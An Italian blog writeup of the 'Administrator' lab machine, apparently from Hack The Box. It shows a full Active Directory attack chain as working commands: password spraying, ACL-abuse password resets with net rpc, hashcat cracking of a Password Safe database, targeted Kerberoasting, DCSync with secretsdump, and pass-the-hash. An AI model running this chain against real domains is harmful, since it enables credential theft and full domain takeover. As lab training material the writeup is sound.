+++
date = '2026-12-28T23:44:09+01:00'
draft = false
title = 'Administrator Writeup IT'
+++

**Autore**: **`joy.scd01`**
 
**Data**: **`30/01/2025`**
 
![pwn.png](/images/imgs_administrator/pwn.png)
 
---
# Introduzione
 
**_Administrator_** è un ambiente **Active Directory** di difficoltà **Medium** in scenario **assumed-breach**: si parte con un account di dominio a bassi privilegi (**`Olivia`**) e si prosegue lungo una catena di abusi di ACL, reset di password e riutilizzo di credenziali tra servizi.

Mappate le ACL con **BloodHound**, si resettano in sequenza le password di due utenti per poi spostarsi su una share FTP contenente un database **Password Safe** con credenziali in chiaro. Da lì, un permesso **GenericWrite** apre la strada ad un **Targeted Kerberoasting** fino al **DCSync** diretto. Nessun passaggio è particolarmente complesso di per sé: la macchina si guadagna il rating Medium più che altro per la quantità di step da concatenare.

---
# Tecniche Utilizzate
 
- **Password Spraying (credential reuse)**
- **BloodHound AD Mapping**
- **ACL Abuse (GenericAll / ForceChangePassword)**
- **Password Reset via net rpc**
- **FTP Credential Reuse**
- **Password Safe Database Cracking**
- **GenericWrite Abuse via Targeted Kerberoasting**
- **DCSync**
- **Pass-the-Hash**
 
---
# Enumerazione
 
## nmap

Scansione iniziale su tutte le porte:
 
```bash
nmap -p- administrator -Pn
```
 
```text
PORT      STATE SERVICE
21/tcp    open  ftp
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
47001/tcp open  winrm
```

Scansione mirata con script e rilevamento servizi:
 
```bash
nmap -sC -sV administrator -Pn
```
 
```text
PORT     STATE SERVICE       VERSION
21/tcp   open  ftp           Microsoft ftpd
| ftp-syst:
|_  SYST: Windows_NT
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-15 20:11:05Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
 
Host script results:
| smb2-time:
|   date: 2026-12-15T20:11:09
|_  start_date: N/A
|_clock-skew: 7h00m03s
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
```
 
Ho aggiunto **`administrator.htb`** e **`dc.administrator.htb`** al mio **`/etc/hosts`**.
 
## Enumerazione FTP
 
L'autenticazione anonima era disabilitata.
 
## Enumerazione SMB
 
Partendo dalle credenziali di **`Olivia`**:
 
```bash
nxc smb administrator.htb -u Olivia -p 'ichliebedich' --shares
```
 
![smb.png](/images/imgs_administrator/smb.png)
 
Tre share leggibili: **`IPC$`**, **`NETLOGON`** e **`SYSVOL`**, ma nulla di interessante.
 
```bash
nxc smb administrator.htb -u Olivia -p 'ichliebedich' --users
```
 
![users.png](/images/imgs_administrator/users.png)
 
Questo ha restituito la lista di utenti del dominio:
 
```text
emily
olivia
michael
benjamin
ethan
alexander
emma
krbtgt
administrator
```
 
Ipotizzando un **riutilizzo delle password**, ho testato quella di **`Olivia`** sull'intera lista tramite **password spraying**:
 
```bash
nxc smb administrator.htb -u users.txt -p 'ichliebedich' --continue-on-success
```
 
![spray_fail.png](/images/imgs_administrator/spray_fail.png)
 
Niente. Ho provato anche il classico pattern **`username:username`**:
 
```bash
nxc smb administrator.htb -u users.txt -p users.txt --continue-on-success
```
 
Niente.
 
## Kerberos
 
Ho provato a fare **Kerberoasting**:
 
```bash
GetUserSPNs.py administrator.htb/Olivia:"ichliebedich" -dc-ip <DC_IP>
```
 
Nessun risultato.
 
---
# Foothold Iniziale | ACL Abuse Chain
 
Esclusi i low-hanging fruit, ho mappato il dominio con **BloodHound**:
 
```bash
bloodhound-python -u Olivia -p 'ichliebedich' -ns 10.129.1.204 -d administrator.htb -c all --zip
```
 
![harvest.png](/images/imgs_administrator/harvest.png)
 
Il grafo mostrava una breve catena di ACL a partire da **`Olivia`**:
 
![hound1.png](/images/imgs_administrator/hound1.png)
 
- **`Olivia`** ha **`GenericAll`** su **`Michael`**.
 
![hound2.png](/images/imgs_administrator/hound2.png)
 
- **`Michael`** ha **`ForceChangePassword`** su **`Benjamin`**, che appartiene al gruppo **`SHARE MODERATORS`**.
 
![hound3.png](/images/imgs_administrator/hound3.png)
 
**`SHARE MODERATORS`** non è un gruppo default di AD, quindi inizialmente non sapevo a cosa mi sarebbe potuto servire, ma d'altra parte era l'unico percorso visibile.
 
Per prima cosa, ho usato il **`GenericAll`** per resettare la password di **`Michael`**:
 
```bash
net rpc password "Michael" "Stars1%" -U "ADMINISTRATOR.HTB"/"Olivia"%"ichliebedich" -S "DC.ADMINISTRATOR.HTB"
```
 
Ho validato le nuove credenziali:
 
```bash
nxc smb administrator.htb -u michael -p 'Stars1%'
```
 
![passchange.png](/images/imgs_administrator/passchange.png)
 
Funzionavano, ma **`Michael`** non aveva né accesso remoto né accesso ad FTP. Sono quindi passato al secondo step della catena, sfruttando il diritto **`ForceChangePassword`** su **`Benjamin`**:
 
```bash
net rpc password "Benjamin" 'Stars1%' -U "ADMINISTRATOR.HTB"/"Michael"%"Stars1%" -S "dc.administrator.htb"
```
 
Ancora nessun accesso remoto, ma stavolta le credenziali funzionavano su FTP: proprio il servizio controllato da **`SHARE MODERATORS`**.
 
---
# Lateral Movement | Password Safe Database Cracking
 
![ftp.png](/images/imgs_administrator/ftp.png)
 
Accedendo via FTP come **`Benjamin`**, ho trovato il file **`Backup.psafe3`**.
 
**Nota**: _**`.psafe3`** è il formato di database utilizzato da **Password Safe**. L'intero archivio è protetto da un'unica master password, derivata tramite SHA-256. Craccabile con **hashcat** in modalità 5200._
 
L'ho scaricato e ho craccato la master password:
 
```bash
hashcat -m 5200 Backup.psafe3 /usr/share/wordlists/rockyou.txt
```
 
![psafec.png](/images/imgs_administrator/psafec.png)
 
Ho aperto il database e ho trovato la password in chiaro di **`Emily`** salvata al suo interno.
 
![db.png](/images/imgs_administrator/db.png)
 
Accesso remoto:
 
```bash
evil-winrm -i administrator.htb -u emily -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
```
 
![userf.png](/images/imgs_administrator/userf.png)
 
**User flag.**
 
---
# Privilege Escalation | Targeted Kerberoasting & DCSync
 
Tornando su **BloodHound**, ho tracciato il percorso verso la compromissione del dominio a partire da **`Emily`**:
 
![hound4.png](/images/imgs_administrator/hound4.png)
 
- **`Emily`** ha **`GenericWrite`** su **`Ethan`**.
 
![hound5.png](/images/imgs_administrator/hound5.png)
 
- **`Ethan`** ha il permesso **`GetChangesAll`** (**DCSync**) sul dominio.
 
Grazie a **`GenericWrite`**, **`Emily`** può impostare un SPN temporaneo su **`Ethan`**, che di norma ne è sprovvisto, esponendolo così al kerberoasting.
 
```bash
sudo ntpdate administrator.htb && python3 targetedKerberoast.py -v -d 'administrator.htb' -u 'emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
```
 
![kerberoast.png](/images/imgs_administrator/kerberoast.png)
 
Ho craccato il **TGS**:
 
```bash
john --format=krb5tgs ethan.hash --wordlist=/usr/share/wordlists/rockyou.txt
```
 
![cracked.png](/images/imgs_administrator/cracked.png)
 
A quel punto mancava un solo comando per dumpare gli hash del dominio: 
 
```bash
secretsdump.py 'administrator.htb'/'ethan':'limpbizkit'@'DC.ADMINISTRATOR.HTB'
```
 
![dcsync.png](/images/imgs_administrator/dcsync.png)
 
Ho passato l'hash di **`Administrator`** direttamente a WinRM:
 
```bash
evil-winrm -i administrator.htb -u Administrator -H '<hash>'
```
 
![root.png](/images/imgs_administrator/root.png)
 
**Root flag.**
 
---
# Considerazioni Finali
 
Nel complesso ho trovato **_Administrator_** una macchina piuttosto semplice: si guadagna il rating **Medium** quasi esclusivamente per la lunghezza dell’exploitation chain: nessun passaggio è davvero complicato di per sé (due reset di password, un database di Password Safe da crackare, lo sfruttamento GenericWrite alla fine), alla fine il vero lavoro è solo seguire il filo che **BloodHound** traccia tra un utente e l'altro.
 